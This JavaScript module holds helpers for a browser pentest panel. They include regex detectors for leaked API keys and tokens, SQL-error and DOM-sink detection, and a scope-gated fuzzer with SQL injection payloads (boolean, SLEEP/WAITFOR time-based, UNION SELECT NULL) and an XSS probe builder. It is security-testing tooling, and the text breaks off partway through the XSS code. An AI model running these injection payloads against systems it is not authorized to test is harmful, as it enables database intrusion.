// Pure helpers for the Pentest DevTools panel (owner, Nov 30 2026: "integrate it in our own
// network, in real time"). No DOM, no chrome.*: everything here is tested from lib.test.mjs. The
// panel (panel.js) feeds these HAR entries from chrome.devtools.network and shows what they return.
//
// Everything is a read of what the page already sent or received. Nothing here sends a request,
// and the scope gate (the helper's scope.txt) still guards the one thing that does (resend).

/** Collapse a path's identifier segments to ":id" so many requests fold into one endpoint:
 *  "/users/123/orders/4a2f" -> "/users/:id/orders/:id". Numbers, uuids and long hex are ids. */
export function pathTemplate(path) {
  return String(path || "/")
    .split("/")
    .map((seg) => {
      if (!seg) return seg;
      if (/^\d+$/.test(seg)) return ":id";
      if (/^[0-9a-f]{8}-[0-9a-f-]{20,}$/i.test(seg)) return ":id"; // uuid
      if (/^[0-9a-f]{12,}$/i.test(seg)) return ":id"; // long hex
      if (/\d{4,}/.test(seg)) return ":id"; // a token with a long number in it
      return seg;
    })
    .join("/");
}

/** A stable endpoint key for the API inventory: "METHOD host/templated-path" (no query). */
export function endpointKey(method, url) {
  try {
    const u = new URL(url);
    return `${(method || "GET").toUpperCase()} ${u.hostname}${pathTemplate(u.pathname)}`;
  } catch {
    return `${(method || "GET").toUpperCase()} ${url}`;
  }
}

/** The host of a URL, or "" when it cannot be read. */
export function hostOf(url) {
  try {
    return new URL(url).hostname;
  } catch {
    return "";
  }
}

/** A short "host/path" for the request list, without the query. */
export function shortUrl(url, n = 60) {
  try {
    const u = new URL(url);
    const s = u.hostname + (u.pathname === "/" ? "" : u.pathname);
    return s.length > n ? s.slice(0, n - 1) + "…" : s;
  } catch {
    return String(url).slice(0, n);
  }
}

/** base64url (or plain base64) -> string, or null. No padding needed. */
export function b64urlDecode(s) {
  try {
    const t = s.replace(/-/g, "+").replace(/_/g, "/");
    const pad = t.length % 4 ? t + "=".repeat(4 - (t.length % 4)) : t;
    const bin = atob(pad);
    // Treat the bytes as UTF-8.
    const bytes = Uint8Array.from(bin, (c) => c.charCodeAt(0));
    return new TextDecoder().decode(bytes);
  } catch {
    return null;
  }
}

/** Three base64url parts separated by dots: the shape of a JWT. */
export function looksLikeJwt(s) {
  return typeof s === "string" && /^[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*$/.test(s.trim());
}

/** A JWT read into { header, payload, warnings }, or null if it is not one. Reading only: the
 *  signature is never checked or made, and alg=none / an expired token are flagged, not exploited. */
export function parseJwt(token) {
  if (!looksLikeJwt(token)) return null;
  const [h, p] = token.trim().split(".");
  const header = safeJson(b64urlDecode(h));
  const payload = safeJson(b64urlDecode(p));
  if (!header || !payload) return null;
  const warnings = [];
  if (String(header.alg).toLowerCase() === "none") warnings.push("alg is “none”: the token is unsigned");
  if (typeof payload.exp === "number") {
    const when = new Date(payload.exp * 1000);
    const said = Number.isNaN(when.getTime()) ? "at a date that cannot be read" : when.toISOString(); // toISOString throws on it
    warnings.push(payload.exp * 1000 < Date.now() ? `expired ${said}` : `expires ${said}`);
  }
  return { header, payload, warnings };
}

function safeJson(text) {
  if (text == null) return null;
  try {
    const v = JSON.parse(text);
    return v && typeof v === "object" ? v : null;
  } catch {
    return null;
  }
}

/** Parameters whose name or value reads like an identifier someone might swap to reach another
 *  person's record (an IDOR hint). A hint to look, not a finding: the panel marks them so the
 *  tester can try them. `pairs`: [{name, value, where}]. */
export function idHints(pairs) {
  const nameRe = /(^|_|-|\b)(id|uid|uuid|guid|user|userid|account|acct|profile|cust|customer|order|invoice|txn|transaction|ref|record|row|num|no|key|token|email|mobile|phone|roll|reg|enrol)(id)?($|_|-|\b)/i;
  const out = [];
  for (const p of pairs) {
    const name = String(p.name || "");
    const value = String(p.value ?? "");
    const byName = nameRe.test(name);
    // A value that is a bare number, or a long hex/uuid, is swappable even if the name is opaque.
    const byValue = /^\d{1,12}$/.test(value) || /^[0-9a-f]{8,}$/i.test(value) || /^[0-9a-f-]{32,36}$/i.test(value);
    if (byName || byValue) out.push({ name, value, where: p.where || "", why: byName ? "name" : "value" });
  }
  return out;
}

const SECURITY_HEADERS = [
  ["content-security-policy", "No Content-Security-Policy: the page sets no limit on where scripts and content may come from"],
  ["strict-transport-security", "No Strict-Transport-Security: the browser is not told to stay on https"],
  ["x-frame-options", "No X-Frame-Options (and no CSP frame-ancestors): the page may be framed for clickjacking"],
  ["x-content-type-options", "No X-Content-Type-Options: the browser may guess a response's type (MIME sniffing)"],
];

/** Missing response-security headers worth noting. `headers`: [{name, value}]. An HTML document
 *  is held to more than an image or a script. */
export function headerFindings(headers, mime = "") {
  const have = new Set((headers || []).map((h) => String(h.name || "").toLowerCase()));
  const framed = (headers || []).some((h) => /^content-security-policy$/i.test(h.name || "") && /(^|;)\s*frame-ancestors\b/i.test(h.value || ""));
  const isDoc = /html/i.test(mime) || mime === "";
  const out = [];
  for (const [name, note] of SECURITY_HEADERS) {
    if (have.has(name)) continue;
    if (name === "x-frame-options" && framed) continue; // the CSP says who may frame it
    if (!isDoc && name !== "strict-transport-security") continue; // only HSTS matters for sub-resources
    out.push(note);
  }
  return out;
}

/** Weak flags on cookies the response sets. `setCookies`: the raw Set-Cookie values. */
export function cookieFindings(setCookies) {
  const out = [];
  for (const raw of setCookies || []) {
    const name = String(raw).split("=")[0].trim();
    const low = String(raw).toLowerCase();
    const miss = [];
    if (!/\bhttponly\b/.test(low)) miss.push("HttpOnly");
    if (!/\bsecure\b/.test(low)) miss.push("Secure");
    if (!/\bsamesite=/.test(low)) miss.push("SameSite");
    if (miss.length) out.push({ name, missing: miss });
  }
  return out;
}

/** A curl command for a HAR-like entry. Single-quoted for a POSIX shell; a body is sent with
 *  --data-raw. Cookies stay in the Cookie header so the command is self-contained. */
export function toCurl(entry) {
  const q = (s) => "'" + String(s).replace(/'/g, "'\\''") + "'";
  const req = entry.request || {};
  const parts = ["curl", q(req.url || "")];
  if (req.method && req.method !== "GET") parts.push("-X", req.method);
  for (const h of req.headers || []) {
    const n = String(h.name || "");
    if (n.startsWith(":")) continue; // HTTP/2 pseudo-headers
    if (/^(content-length|host)$/i.test(n)) continue;
    parts.push("-H", q(`${n}: ${h.value}`));
  }
  const body = req.postData && (req.postData.text || "");
  if (body) parts.push("--data-raw", q(body));
  return parts.join(" ");
}

// Secrets a response should never hand to a visitor. Each: a name, the pattern, and how many
// characters to keep when showing it (the rest is masked, and nothing here is ever logged).
const SECRET_RULES = [
  ["AWS access key id", /\bAKIA[0-9A-Z]{16}\b/g, 4],
  ["AWS secret key", /\baws_secret_access_key["'\s:=]+([A-Za-z0-9/+]{40})\b/gi, 3],
  ["Google API key", /\bAIza[0-9A-Za-z_-]{35}\b/g, 6],
  ["Stripe live key", /\bsk_live_[0-9A-Za-z]{10,}\b/g, 8],
  ["Stripe publishable key", /\bpk_live_[0-9A-Za-z]{10,}\b/g, 8],
  ["Slack token", /\bxox[baprs]-[0-9A-Za-z-]{10,}\b/g, 10],
  ["GitHub token", /\bgh[pousr]_[0-9A-Za-z]{36,}\b/g, 7],
  ["Google OAuth client secret", /\bGOCSPX-[0-9A-Za-z_-]{20,}\b/g, 7],
  ["Private key block", /-----BEGIN (?:RSA |EC |OPENSSH |DSA |PGP )?PRIVATE KEY-----/g, 999],
  ["Firebase/Google service key", /"private_key"\s*:\s*"-----BEGIN/g, 999],
  ["Authorization bearer token", /\bBearer\s+[A-Za-z0-9._~+/-]{20,}=*/g, 10],
  ["Generic api key/secret", /\b(?:api[_-]?key|secret|access[_-]?token|client[_-]?secret|password)["'\s:=]+["']?([A-Za-z0-9._~+/-]{12,})\b/gi, 4],
];

/** Mask a secret, keeping the first `keep` characters. */
function maskSecret(s, keep) {
  s = String(s);
  if (keep >= 999 || s.length <= keep + 2) return s.length > 48 ? s.slice(0, 24) + "…" : s;
  return s.slice(0, keep) + "…" + "•".repeat(Math.min(6, s.length - keep));
}

/** Secrets exposed in text a response handed over (owner, Nov 30 2026: "see if any API key or
 *  other things are leaking"). Reading only. Returns [{ kind, sample }] with each value masked;
 *  de-duplicated so one key shown once. */
export function secretFindings(text) {
  if (!text || typeof text !== "string") return [];
  const body = text.length > 2_000_000 ? text.slice(0, 2_000_000) : text;
  const seen = new Set();
  const out = [];
  for (const [kind, re, keep] of SECRET_RULES) {
    re.lastIndex = 0;
    let m;
    while ((m = re.exec(body)) && out.length < 60) {
      const hit = m[1] || m[0];
      const key = kind + ":" + hit;
      if (seen.has(key)) continue;
      seen.add(key);
      out.push({ kind, sample: maskSecret(hit, keep) });
    }
  }
  return out;
}

// SQL database error signatures: when these show in a response, the app is leaking DB errors —
// a strong sign a parameter reaches a query unescaped (possible SQL injection). Detection only.
const SQL_ERRORS = [
  /SQL syntax.*MySQL/i, /\bWarning.*\bmysqli?_/i, /\bMySqlException\b/i,
  /PostgreSQL.*ERROR/i, /\bpg_query\(\)/i, /\bPG::\w*Error/i,
  /ORA-\d{5}/i, /\bOracleException\b/i,
  /Microsoft OLE DB Provider for SQL Server/i, /\bSqlException\b/i, /Unclosed quotation mark after the character string/i,
  /\bSQLite3?::\w*Exception/i, /\bsqlite3?_\w+\(\)/i,
  /\bODBC\b.*\bDriver\b.*\berror/i,
];

// A response that leaks the server's internals (a stack trace, a framework debug page).
const INFO_LEAKS = [
  [/\bStack ?Trace\b|\bat [\w.$]+\([\w.]+:\d+\)/i, "a stack trace"],
  [/\bFatal error\b:.*on line \d+|Warning:.*on line \d+/i, "a PHP error with a file path"],
  [/Traceback \(most recent call last\)/i, "a Python traceback"],
  [/Whoops, looks like something went wrong|Symfony\\Component|Illuminate\\/i, "a framework debug page"],
  [/\bException\b.*\bat line \d+|System\.\w+Exception/i, "a .NET/Java exception"],
  // The private ranges only (172.217.x.x is Google, and "10.15.7.3" alone could be a version, but
  // an address in 10/8 looks the same).
  [/(?<![\d.])(?:10\.\d{1,3}|172\.(?:1[6-9]|2\d|3[01])|192\.168)\.\d{1,3}\.\d{1,3}(?![\d.])/, "an internal IP address"],
];

/** SQL errors and server internals leaked in a response body. [{ kind, note }]. Detection only:
 *  it finds a leak the site already returned; it sends nothing. */
export function leakFindings(text) {
  if (!text || typeof text !== "string") return [];
  const body = text.length > 1_000_000 ? text.slice(0, 1_000_000) : text;
  const out = [];
  if (SQL_ERRORS.some((re) => re.test(body))) out.push({ kind: "SQL error", note: "the response leaks a database error — a parameter may reach a query unescaped (test for SQL injection with Edit & resend)" });
  for (const [re, what] of INFO_LEAKS) {
    if (re.test(body)) out.push({ kind: "Info leak", note: `the response exposes ${what}` });
  }
  return out;
}

// Client-side crypto on credentials (owner, Nov 30 2026: "when you type a password it hashes or
// encrypts it — trace where that comes from, front end or back end, and flag it if exploitable").
// A password hashed or encrypted in the browser is usually a weakness: the algorithm is public, the
// transformed value can be replayed, and it gives false assurance over TLS. We detect it in a
// script's own body so the finding points back to the file it comes from. Detection only.
const CRYPTO_SIGNS = [
  ["CryptoJS", /\bCryptoJS\b/],
  ["Web Crypto (crypto.subtle)", /crypto\.subtle|SubtleCrypto|msCrypto/],
  ["JSEncrypt (RSA)", /\bJSEncrypt\b/i],
  ["node-forge", /\bforge\.(?:pki|rsa|md|cipher)/],
  ["bcrypt.js", /\bbcrypt\b/i],
  ["SJCL", /\bsjcl\b/],
  ["a hash function", /\b(?:md5|sha1|sha256|sha512|hmac|pbkdf2|scrypt|argon2)\s*\(/i],
];
const CRED_TERM = /password|passwd|passphrase|\bpwd\b|credential/i;

/** Signs that a script transforms credentials in the browser. `url` is the script's own address,
 *  so the finding traces back to where it comes from. Returns [{ lib, note }]. */
export function credentialCryptoFindings(text, url = "") {
  if (!text || typeof text !== "string") return [];
  const body = text.length > 2_000_000 ? text.slice(0, 2_000_000) : text;
  if (!CRED_TERM.test(body)) return []; // only when credentials are in play
  const out = [];
  for (const [lib, re] of CRYPTO_SIGNS) {
    if (re.test(body)) out.push({ lib, note: `${lib} is used where a credential is handled${url ? `, in ${url}` : ""} — the password may be hashed or encrypted in the browser. Confirm whether the server trusts this client value (replayable; algorithm is public).` });
  }
  return out;
}

// DOM sinks a malicious value could reach (DOM-XSS and friends). Leads to check, not proof.
const SINKS = [
  ["eval()", /\beval\s*\(/],
  ["new Function()", /new\s+Function\s*\(/],
  ["document.write()", /document\.write(?:ln)?\s*\(/],
  ["innerHTML assignment", /\.innerHTML\s*=/],
  ["insertAdjacentHTML()", /insertAdjacentHTML\s*\(/],
  ["React dangerouslySetInnerHTML", /dangerouslySetInnerHTML/],
  ["postMessage to any origin (\"*\")", /postMessage\s*\([^,]+,\s*(['"])\*\1\s*\)/],
];

/** DOM sinks present in a script — places an attacker-controlled value could become code or markup.
 *  Returns [{ sink, note }]. Leads only. */
export function sinkFindings(text) {
  if (!text || typeof text !== "string") return [];
  const body = text.length > 2_000_000 ? text.slice(0, 2_000_000) : text;
  const out = [];
  for (const [sink, re] of SINKS) {
    if (re.test(body)) out.push({ sink, note: `${sink} is present — if a value an attacker controls reaches it, it may run as code or markup (DOM-XSS). Check what feeds it.` });
  }
  return out;
}

// Identity variables (owner, Nov 30 2026: "a session/profile switch, N identities, and a Burp-like
// language where $1.user, $2.cookie reference a given identity"). An identity is a set of fields
// (user, pass, cookie, auth/token, or any custom key). In a resend's URL, headers or body, "$N.key"
// is replaced by identity N's field, so one saved request can be fired as any account. This is the
// basis of N-token BOLA/access-control testing: fire the same request as each identity and compare.
//
// identities: [{ label, fields: { user, pass, cookie, auth, ... } }] (index 1 = $1).
export function substituteVars(text, identities) {
  const missing = [];
  const out = String(text == null ? "" : text).replace(/\$(\d+)\.([A-Za-z_][\w-]*)/g, (m, n, key) => {
    const id = identities[Number(n) - 1];
    const val = id && id.fields ? id.fields[key] : undefined;
    if (val == null || val === "") { missing.push(m); return m; }
    return String(val);
  });
  return { text: out, missing };
}

/** Apply substitution to a whole request (url, headers [{name,value}], body). Returns the request
 *  with vars resolved and the list of any unresolved $N.key tokens. */
export function applyVars(req, identities) {
  const missing = new Set();
  const take = (s) => { const r = substituteVars(s, identities); r.missing.forEach((x) => missing.add(x)); return r.text; };
  return {
    url: take(req.url || ""),
    method: req.method,
    headers: (req.headers || []).map((h) => ({ name: h.name, value: take(h.value) })),
    body: take(req.body || ""),
    missing: [...missing],
  };
}

// ---- One Issue model (Fable's review, Nov 30 2026) --------------------------
// Every check — a header rule, a secret pattern, a site audit, a confirmed resend — produces
// Issues in this one shape, into one store. Each view (per-request Findings, the session Issues
// list, the report) is a projection of that store. A new check adds no new UI.
//
// level: "request" | "endpoint" | "host" — how widely the issue applies (drives dedup).
// severity: "high" | "medium" | "low" | "info".
// tier: "finding" (a fact) | "lead" (a hypothesis to test) | "confirmed" (proven by a resend).
// confidence: "firm" | "tentative".

export const SEVERITY_ORDER = { high: 0, medium: 1, low: 2, info: 3 };

function urlParts(url) {
  try {
    const u = new URL(url);
    return { host: u.hostname, path: u.pathname };
  } catch {
    return { host: "", path: "" };
  }
}

/** A stable id for de-duplication: the same host-level fact (missing HSTS), or the same leaked
 *  key, collapses to one issue however many requests show it. */
function fingerprint(source, level, where, key) {
  const scope = level === "host" ? where.host : level === "endpoint" ? where.host + where.path : where.host + where.path + "#" + (where.reqId ?? "");
  return `${source}|${level}|${scope}|${key}`;
}

/** Every issue computable from one captured exchange: its request and (optionally) its response
 *  body. Pure and tested. Nothing is sent. `reqId` ties each issue back to its evidence request. */
export function collectIssues(entry, bodyText, reqId) {
  const req = entry.request || {};
  const res = entry.response || {};
  const { host, path } = urlParts(req.url || "");
  const at = { host, path, reqId };
  const out = [];
  const add = (o) => out.push({ host, path, url: req.url || "", reqId, ...o });

  // Exposed secrets — facts, high severity, de-duped by the masked value (host-level: one key is
  // one issue wherever it shows).
  for (const s of secretFindings(bodyText || "")) {
    add({ fingerprint: fingerprint("secret", "host", at, s.kind + ":" + s.sample), level: "host", severity: "high", tier: "finding", confidence: "firm", title: `Exposed ${s.kind}`, detail: s.sample, source: "secret-scan" });
  }
  // SQL errors / server leaks — findings, per endpoint.
  for (const l of leakFindings(bodyText || "")) {
    const high = l.kind === "SQL error";
    add({ fingerprint: fingerprint("leak", "endpoint", at, l.kind), level: "endpoint", severity: high ? "high" : "medium", tier: "finding", confidence: "firm", title: l.kind, detail: l.note, source: "leak-scan" });
  }
  // Missing security headers — host-level facts (one per host, not per request).
  const mime = (res.content && res.content.mimeType) || "";
  for (const f of headerFindings(res.headers || [], mime)) {
    const key = f.split(":")[0];
    add({ fingerprint: fingerprint("header", "host", at, key), level: "host", severity: "low", tier: "finding", confidence: "firm", title: key, detail: f, source: "header-check" });
  }
  // Weak cookie flags — host-level.
  const setCookies = (res.headers || []).filter((h) => String(h.name).toLowerCase() === "set-cookie").map((h) => h.value);
  for (const c of cookieFindings(setCookies)) {
    add({ fingerprint: fingerprint("cookie", "host", at, c.name), level: "host", severity: "medium", tier: "finding", confidence: "firm", title: `Cookie ${c.name} missing ${c.missing.join(", ")}`, detail: `Set-Cookie for ${c.name} lacks ${c.missing.join(", ")}`, source: "cookie-check" });
  }
  // Swappable ids — LEADS (a hypothesis to test by resending), per endpoint, kept apart from facts.
  for (const h of idHints(requestPairs(entry))) {
    add({ fingerprint: fingerprint("idor", "endpoint", at, h.name), level: "endpoint", severity: "low", tier: "lead", confidence: "tentative", title: `Swappable id: ${h.name}`, detail: `${h.name} = ${h.value} (in the ${h.where}); try another value to check for IDOR/BOLA.`, source: "id-hint" });
  }
  // Script/HTML bodies: client-side credential crypto (traced to the file) and DOM sinks.
  const isCode = /javascript|ecmascript|html/i.test(mime) || /\.(js|mjs)(\?|$)/i.test(req.url || "") || mime === "";
  if (isCode && bodyText) {
    for (const c of credentialCryptoFindings(bodyText, req.url || "")) {
      add({ fingerprint: fingerprint("client-crypto", "endpoint", at, c.lib), level: "endpoint", severity: "medium", tier: "lead", confidence: "tentative", title: `Client-side credential crypto: ${c.lib}`, detail: c.note, source: "client-crypto" });
    }
    for (const s of sinkFindings(bodyText)) {
      add({ fingerprint: fingerprint("dom-sink", "endpoint", at, s.sink), level: "endpoint", severity: "low", tier: "lead", confidence: "tentative", title: `DOM sink: ${s.sink}`, detail: s.note, source: "dom-sink" });
    }
  }
  return out;
}

/** Merge new issues into a store (a plain object keyed by fingerprint), collecting evidence
 *  request ids and keeping the strongest tier. Returns the store. */
export function mergeIssues(store, issues) {
  for (const iss of issues) {
    const cur = store[iss.fingerprint];
    if (cur) {
      if (iss.reqId != null && !cur.evidence.includes(iss.reqId)) cur.evidence.push(iss.reqId);
      if (iss.tier === "confirmed") cur.tier = "confirmed";
    } else {
      store[iss.fingerprint] = { ...iss, evidence: iss.reqId == null ? [] : [iss.reqId] };
    }
  }
  return store;
}

/** The store's issues, most severe first (leads after facts at equal severity). */
export function rankedIssues(store) {
  return Object.values(store).sort((a, b) => {
    const s = SEVERITY_ORDER[a.severity] - SEVERITY_ORDER[b.severity];
    if (s) return s;
    const tierRank = (t) => (t === "confirmed" ? 0 : t === "finding" ? 1 : 2);
    return tierRank(a.tier) - tierRank(b.tier);
  });
}

/** A redacted Markdown report of the session's issues, for a proof-of-concept write-up. Secrets
 *  stay masked (they already are in the store). */
export function reportMarkdown(store, meta = {}) {
  const items = rankedIssues(store);
  const lines = [];
  lines.push(`# Security test report`);
  const hosts = [...new Set(items.map((i) => i.host).filter(Boolean))];
  if (hosts.length) lines.push(`\n**Hosts in this report:** ${hosts.join(", ")}`);
  // Observed hosts do not prove authorization. State the scope on file, or say plainly when it could
  // not be read — never let a report imply the testing was authorized when that was not verified.
  if (meta.scope) lines.push(`\n**Scope on file:** ${meta.scope}`);
  else lines.push(`\n**Scope unavailable. Authorization could not be verified.**`);
  lines.push(`\n**When:** ${new Date().toISOString()}`);
  lines.push(`\n**Issues:** ${items.length}\n`);
  const bySev = { high: [], medium: [], low: [], info: [] };
  for (const i of items) (bySev[i.severity] || bySev.info).push(i);
  for (const sev of ["high", "medium", "low", "info"]) {
    if (!bySev[sev].length) continue;
    lines.push(`\n## ${sev.toUpperCase()} (${bySev[sev].length})\n`);
    for (const i of bySev[sev]) {
      lines.push(`### ${i.title}  _(${i.tier})_`);
      lines.push(`- **Where:** ${i.level} — ${i.host}${i.path || ""}`);
      lines.push(`- **Detail:** ${i.detail}`);
      if (i.evidence && i.evidence.length) lines.push(`- **Seen in:** ${i.evidence.length} request(s)`);
      lines.push("");
    }
  }
  lines.push("\n_Generated by Gamblium Pentest. Observed hosts do not prove authorization — test only what you own or are authorised to test._");
  return lines.join("\n");
}

/** Form encoding to text. A stray % (which a site may well send) is left as it is. */
export function formDecode(s) {
  const plain = String(s ?? "").replace(/\+/g, " ");
  try {
    return decodeURIComponent(plain);
  } catch {
    return plain;
  }
}

/** "a=1&b" -> [{name, value}], still encoded as HAR has them. A key without "=" has no value. */
export function formParams(body) {
  return String(body || "").split("&").filter(Boolean).map((kv) => {
    const i = kv.indexOf("=");
    return i < 0 ? { name: formDecode(kv), value: "" } : { name: formDecode(kv.slice(0, i)), value: kv.slice(i + 1) };
  });
}

/** Form/query pairs of a request, each tagged where it came from, for the editable field table
 *  and the id hints. */
export function requestPairs(entry) {
  const req = entry.request || {};
  const out = [];
  for (const p of req.queryString || []) out.push({ name: p.name, value: p.value, where: "query" });
  const pd = req.postData;
  if (pd && Array.isArray(pd.params)) {
    for (const p of pd.params) out.push({ name: p.name, value: formDecode(p.value), where: "body" });
  }
  return out;
}

// ---- Guided single-parameter fuzzer (owner, Dec 29 2026) --------------------
// A small, conservative wordlist tried against ONE chosen parameter of one in-scope request, one at
// a time, rate-limited (view.js runs the loop and calls the scope-gated pentest-send per payload).
// Error- and boolean-based only: nothing time-based, stacked, or destructive. Detection reuses the
// same SQL_ERRORS set the passive Issues panel uses (leakFindings), so passive and active agree.
export const FUZZ_PAYLOADS = [
  { v: "'", kind: "break" }, { v: '"', kind: "break" }, { v: "`", kind: "break" }, { v: "\\", kind: "break" },
  { v: "''", kind: "break" }, { v: "')", kind: "break" }, { v: "))", kind: "break" }, { v: '")', kind: "break" },
  { v: "'-- -", kind: "comment" }, { v: "'#", kind: "comment" }, { v: "'/*", kind: "comment" },
  { v: "' OR '1'='1", kind: "bool-true" }, { v: "' AND '1'='2", kind: "bool-false" },
  { v: "1 OR 1=1", kind: "bool-true" }, { v: "1 AND 1=2", kind: "bool-false" },
];

/** A copy of `req` with one parameter set to `value`, encoded for where it lives. */
export function setParam(req, loc, value) {
  const out = { url: req.url, method: req.method, headers: (req.headers || []).map((h) => ({ ...h })), body: req.body || "" };
  if (loc.where === "query") {
    const u = new URL(req.url);
    u.searchParams.set(loc.name, value);
    out.url = u.toString();
  } else if (loc.where === "body") {
    const p = new URLSearchParams(req.body || "");
    p.set(loc.name, value);
    out.body = p.toString();
  } else if (loc.where === "header") {
    let found = false;
    out.headers = out.headers.map((h) => (h.name.toLowerCase() === loc.name.toLowerCase() ? ((found = true), { name: h.name, value }) : h));
    if (!found) out.headers.push({ name: loc.name, value });
  }
  return out;
}

/** The parameters of a request a person could fuzz: its query keys, and its urlencoded body keys. */
export function fuzzTargets(req) {
  const out = [];
  try {
    for (const [k] of new URL(req.url).searchParams) out.push({ where: "query", name: k, label: `query · ${k}` });
  } catch { /* a bad URL has no query */ }
  const ctype = (req.headers || []).find((h) => /^content-type$/i.test(h.name))?.value || "";
  if (/urlencoded/i.test(ctype) || (req.body && /^[^=&\s]+=/.test(req.body))) {
    for (const [k] of new URLSearchParams(req.body || "")) out.push({ where: "body", name: k, label: `body · ${k}` });
  }
  return out;
}

/** The run plan: each payload with the request that carries it. Capped so a run is always bounded. */
export function fuzzPlan(req, loc, payloads = FUZZ_PAYLOADS, cap = 200) {
  return payloads.slice(0, cap).map((p) => ({ payload: p.v, kind: p.kind, req: setParam(req, loc, p.v) }));
}

/** What one fuzz response says against the baseline: a leaked SQL error (strong), or an anomaly. */
export function fuzzFindings(baseline, res) {
  const body = res.body || "";
  const sqlError = leakFindings(body).some((f) => f.kind === "SQL error");
  const len = res.bodyLen ?? body.length;
  const base = baseline.bodyLen ?? 0;
  const lenDelta = len - base;
  const statusChanged = (baseline.status ?? 0) !== (res.status ?? 0);
  const bigLen = Math.abs(lenDelta) > Math.max(48, base * 0.1);
  return { sqlError, statusChanged, lenDelta, bigLen, strong: sqlError };
}

/** The boolean-based tell: a true-payload and a false-payload that return different-sized bodies. */
export function booleanDiff(t, f) {
  if (!t || !f) return null;
  const tl = t.bodyLen ?? (t.body || "").length;
  const fl = f.bodyLen ?? (f.body || "").length;
  const differ = Math.abs(tl - fl) > Math.max(16, Math.min(tl, fl) * 0.05);
  return { differ, trueLen: tl, falseLen: fl, status: [t.status ?? 0, f.status ?? 0] };
}

// ---- SQLi oracles beyond error- and boolean-based (owner, Dec 30 2026) -------
// Time-based and UNION column-count. These run only when the person asks ("Deepen"),
// never as part of the quick fuzz: a time payload waits on purpose, and a UNION sweep
// is many requests. Still one in-scope parameter, one request at a time, through the
// scope-gated pentest-send. Nothing destructive — a database sleep is a read that
// returns late, and UNION SELECT NULL reads nothing from any table.

// How long a time payload asks the database to wait, in ms (used to size the threshold).
export const SQLI_SLEEP_MS = 5000;

// A delay the database makes on command. Engines differ on the keyword, so several dialects
// are offered; the caller tries them until one delays (or none do). `-- -` comments out the rest.
export const SQLI_TIME_PAYLOADS = [
  { v: "' AND SLEEP(5)-- -", db: "MySQL" },
  { v: "1 AND SLEEP(5)-- -", db: "MySQL (numeric)" },
  { v: "'; SELECT SLEEP(5)-- -", db: "MySQL (stacked)" },
  { v: "'; WAITFOR DELAY '0:0:5'-- -", db: "MSSQL" },
  { v: "'; SELECT PG_SLEEP(5)-- -", db: "PostgreSQL" },
];

/** A time-based tell: the payload response came back far later than the baseline, and late
 *  enough that ordinary jitter cannot explain it. `baseline` and `res` carry `ms` (round-trip
 *  time) from pentest-send. One large delay is a candidate; the caller confirms by re-running. */
export function timingFinding(baseline, res) {
  const baseMs = Number(baseline?.ms ?? 0);
  const ms = Number(res?.ms ?? 0);
  const delta = ms - baseMs;
  // At least 1 s longer than the baseline AND over 1 s absolute, so a fast jittery page
  // (small baseline) and a normally-slow one (large baseline) both need a real, induced wait.
  const slow = delta >= 1000 && ms >= 1000;
  return { slow, ms, baseMs, delta };
}

/** UNION column-count probes: ' UNION SELECT NULL, then NULL,NULL, … up to maxCols, as the
 *  chosen parameter. Fewest columns first, so the run stops as soon as the count balances. */
export function unionColumnPlan(req, loc, maxCols = 10) {
  const n = Math.max(1, Math.min(25, Number(maxCols) || 10));
  const plan = [];
  for (let c = 1; c <= n; c++) {
    const v = `' UNION SELECT ${Array(c).fill("NULL").join(",")}-- -`;
    plan.push({ columns: c, payload: v, req: setParam(req, loc, v) });
  }
  return plan;
}

/** The column count where the UNION stops erroring: that balances the query, so it is the
 *  table's column count and a UNION injection point. A clean success with NO prior error means
 *  the payload was merely reflected (not injected), so a transition error→success is required.
 *  rows: [{ columns, status, body }] in column order. */
export function unionFindings(rows) {
  const judged = (rows || []).map((r) => ({
    columns: r.columns,
    errored: (r.status ?? 0) >= 500 || leakFindings(r.body || "").some((f) => f.kind === "SQL error"),
    ok: (r.status ?? 0) >= 200 && (r.status ?? 0) < 300,
    status: r.status ?? 0,
  }));
  const sawError = judged.some((j) => j.errored); // a wrong column count errored first
  const hit = judged.find((j) => j.ok && !j.errored); // and this count balanced it
  if (sawError && hit) return { found: true, columns: hit.columns, status: hit.status };
  return { found: false, columns: null };
}

/** One SQL-injection verdict for a parameter from whichever sub-oracles were run (each optional). */
export function sqliVerdict({ error, boolean, timing, union } = {}) {
  const signals = [];
  if (error && error.sqlError) signals.push("error-based (the response leaked a database error)");
  if (boolean && boolean.differ) signals.push(`boolean-based (true/false pair returned ${boolean.trueLen} vs ${boolean.falseLen} bytes)`);
  if (timing && timing.slow) signals.push(`time-based (a sleep payload delayed the response by ${timing.delta} ms)`);
  if (union && union.found) signals.push(`UNION-based (${union.columns} columns)`);
  return { injectable: signals.length > 0, signals, label: signals.length ? `SQL injection — ${signals.join("; ")}` : "no SQL-injection tell this run" };
}

// ---- XSS classifier: reflected, stored and DOM (owner, Dec 30 2026) ----------
// A unique marker is injected together with a small break-out probe; detection asks which parts of
// the probe came back VERBATIM (unescaped). Because the probe carries the marker, nothing on the
// page can be mistaken for it. Reflected and stored reuse the scope-gated pentest-send; DOM is a
// static read of the page's own script. Nothing is executed and nothing is written off the target.

let xssSeq = 0;
/** A unique, markup-inert marker (letters + digits only, so it survives every context unchanged and
 *  is never itself mistaken for markup). Pass a seed in tests for a stable value. */
export function xssMarker(seed) {
  xssSeq = (xssSeq + 1) % 1e6;
  return `gx${seed != null ? seed : Date.now().toString(36) + xssSeq}z`;
}

/** The value to inject for a reflected/stored probe: the marker, then both quote break-outs and a
 *  tag built from the marker. Which of these survive verbatim tells the context and the danger. */
export function xssProbeValue(marker) {
  return `${marker}"'<${marker}>`;
}

/** Where the marker sits in an HTML body: inside a <script>, inside a tag's attribute, inside a tag,
 *  or ordinary text ("html"). Looks only at the text before the occurrence. */
function xssContextAt(text, at) {
  const before = text.slice(Math.max(0, at - 600), at);
  const low = before.toLowerCase();
  if (low.lastIndexOf("<script") > low.lastIndexOf("</script")) return "js";
  const lt = before.lastIndexOf("<"), gt = before.lastIndexOf(">");
  if (lt > gt) {
    const seg = before.slice(lt);
    const dq = (seg.match(/"/g) || []).length, sq = (seg.match(/'/g) || []).length;
    if (dq % 2 === 1) return "attr-double";
    if (sq % 2 === 1) return "attr-single";
    return "tag";
  }
  return "html";
}

/** What a reflected/stored probe response says: did the marker come back, in what context, and did
 *  the dangerous characters survive unescaped so a break-out is possible? `marker` is the bare
 *  marker that `xssProbeValue(marker)` was built from. */
export function xssFinding(body, marker) {
  const text = String(body || "");
  const at = text.indexOf(marker);
